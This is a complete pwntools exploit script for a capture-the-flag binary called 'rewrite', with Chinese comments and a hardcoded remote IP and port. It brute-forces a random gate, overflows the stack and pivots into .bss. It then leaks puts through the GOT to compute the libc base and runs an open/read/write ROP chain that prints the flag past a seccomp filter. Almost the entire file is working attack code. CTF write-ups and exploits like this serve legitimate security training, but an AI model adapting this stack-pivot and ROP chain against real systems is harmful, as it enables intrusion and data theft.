#!/usr/bin/env python3
# ISCTF 2026 pwn - rewrite
# 本地:  python3 exp.py            (需同目录放 flag 文件)
# 远程:  python3 exp.py remote     (会等 word_gate 的 82 秒 sleep)
from pwn import *
import sys, time, re

context.arch = 'amd64'
context.log_level = 'error'

HOST, PORT = '110.42.47.164', 28217
D = './'

# ---- 二进制内固定地址（No PIE） ----
POP_RDI    = 0x40122a   # endbr64; pop rdi; ret
POP_RSI    = 0x401230   # endbr64; pop rsi; ret
POP_RDX    = 0x401236   # endbr64; pop rdx; ret
POP_RBP    = 0x40120d   # pop rbp; ret
LEAVE      = 0x401242   # endbr64; leave; ret
RET        = 0x40101a
PUTS       = 0x401050
READ_FULLY = 0x401266   # read_fully(dst, len)

PUTS_GOT   = 0x404028
NOTE       = 0x404100   # .bss note，pivot 目标
S3         = 0x404500   # stage3 读入地址
STR        = 0x404800   # "flag" 字符串（必须在 S3 的 0x400 窗口内）
BUF        = 0x404880   # flag 读出缓冲（同上）

# ---- 界面字符串（UTF-8，用于 recvuntil） ----
GATE = '开始吧：'.encode()
FAIL = '失败'.encode()
MW   = '改变世界'.encode()
MS   = '改变自己'.encode()
DONE = '终于到了吗'.encode()
NEXT = '下一次'.encode()
OIL  = '加油:'.encode()


def p(*a):
    print(*a, flush=True)


def build(io, libc):
    io.recvuntil(b'Rewrite', timeout=60)
    io.sendline(b'R')                            # 只比首字节 'R'
    io.recvuntil(DONE, timeout=300)              # sleep(82) 之后
    io.recvuntil(MW, timeout=60)

    # --- 1) 把 pivot 链写进 note ---
    io.sendline(b'1')
    io.recvuntil('减少数量'.encode(), timeout=60)
    io.sendline(b'0')                            # "0" < "0x20" → strcmp < 0
    io.recvuntil(b'rewrite:', timeout=60)
    c1 = p64(POP_RDI) + p64(NOTE) + p64(POP_RSI) + p64(0x400) + p64(READ_FULLY)
    io.send(c1.ljust(0x30, b'\x00'))             # read_fully 必须收满 0x30
    io.recvuntil(NEXT, timeout=60)

    # --- 2) 过随机数门（1/256，爆破） ---
    io.recvuntil(MW, timeout=60)
    io.sendline(b'2')
    io.recvuntil(GATE, timeout=60)
    ok = False
    for i in range(5000):
        io.sendline(b'0')
        buf, end = b'', time.time() + 1.0
        while time.time() < end:
            try:
                c = io.recv(timeout=0.2)
            except EOFError:
                c = b''
            if not c:
                break
            buf += c
            if FAIL in buf:
                break
            if MW in buf:
                ok = True
                break
        if ok:
            break
    if not ok:
        raise RuntimeError('random gate not passed')
    p('[*] gate passed after %d tries' % (i + 1))

    # --- 3) 退出菜单 → seccomp → 栈溢出 pivot ---
    io.recvuntil(MS, timeout=60)
    io.sendline(b'0')
    io.recvuntil(OIL, timeout=60)
    io.send(b'A' * 0x10 + p64(NOTE - 8) + p64(LEAVE))   # read_fully(rbp-0x10, 0x20)

    # --- 4) stage2：泄漏 puts，再把 stage3 读进 S3 ---
    s2 = bytearray(0x400)
    c2  = p64(RET) + p64(POP_RDI) + p64(PUTS_GOT) + p64(PUTS)
    # extra RET 只是跳到 READ_FULLY，同时满足 16 字节对齐
    c2 += p64(POP_RDI) + p64(S3) + p64(POP_RSI) + p64(0x400) + p64(RET) + p64(READ_FULLY)
    c2 += p64(POP_RBP) + p64(S3 - 8) + p64(LEAVE)
    s2[0x28:0x28 + len(c2)] = c2                 # 0x00..0x27 是正在执行的 pivot 链，不能踩
    io.send(bytes(s2))

    leak, end = b'', time.time() + 10
    while time.time() < end:
        try:
            c = io.recv(timeout=0.5)
        except EOFError:
            break
        if not c:
            break
        leak += c
        if len(leak) >= 9:
            break
    m = re.search(rb'\n(.{6})', leak, re.S)      # puts 输出 = '\n' + 6 字节原始指针
    if not m:
        raise RuntimeError('leak failed: %r' % leak)
    base = u64(m.group(1).ljust(8, b'\x00')) - libc.symbols['puts']
    if base & 0xfff:
        raise RuntimeError('bad libc base %#x' % base)
    p('[*] libc base = %#x' % base)

    # --- 5) stage3：ORW ---
    OPEN  = base + libc.symbols['open']
    READ  = base + libc.symbols['read']
    WRITE = base + libc.symbols['write']
    c3  = p64(RET)
    c3 += p64(POP_RDI) + p64(STR) + p64(POP_RSI) + p64(0) + p64(POP_RDX) + p64(0) + p64(OPEN)
    c3 += p64(POP_RDI) + p64(3) + p64(POP_RSI) + p64(BUF) + p64(POP_RDX) + p64(0x100) + p64(READ)
    c3 += p64(POP_RDI) + p64(1) + p64(POP_RSI) + p64(BUF) + p64(POP_RDX) + p64(0x100) + p64(WRITE)

    blob = bytearray(0x400)
    blob[0:len(c3)] = c3
    blob[STR - S3:STR - S3 + 8] = b'flag\x00\x00\x00\x00'
    io.send(bytes(blob))

    out, end = b'', time.time() + 8
    while time.time() < end:
        try:
            c = io.recv(timeout=0.5)
        except EOFError:
            break
        if not c:
            break
        out += c
    return out


def main():
    mode = sys.argv[1] if len(sys.argv) > 1 else 'local'
    libc_path = ('./libc.so.6' if mode == 'remote' else '/lib/x86_64-linux-gnu/libc.so.6')
    libc = ELF(libc_path, checksec=False)

    tries = 8 if mode == 'remote' else 1
    for k in range(tries):
        p('[%d] attempt' % k)
        try:
            if mode == 'remote':
                io = remote(HOST, PORT, timeout=300)
            else:
                env = {}
                io = process([D + 'rewrite'], cwd=D, env=env)
            out = build(io, libc)
            io.close()
            p('[%d] out = %r' % (k, out[:80]))
            m = re.search(rb'ISCTF\{[^}]*\}', out)
            if m:
                p('[+] FLAG = %s' % m.group(0).decode())
                return
        except Exception as e:
            p('[%d] %r' % (k, e))


if __name__ == '__main__':
    main()
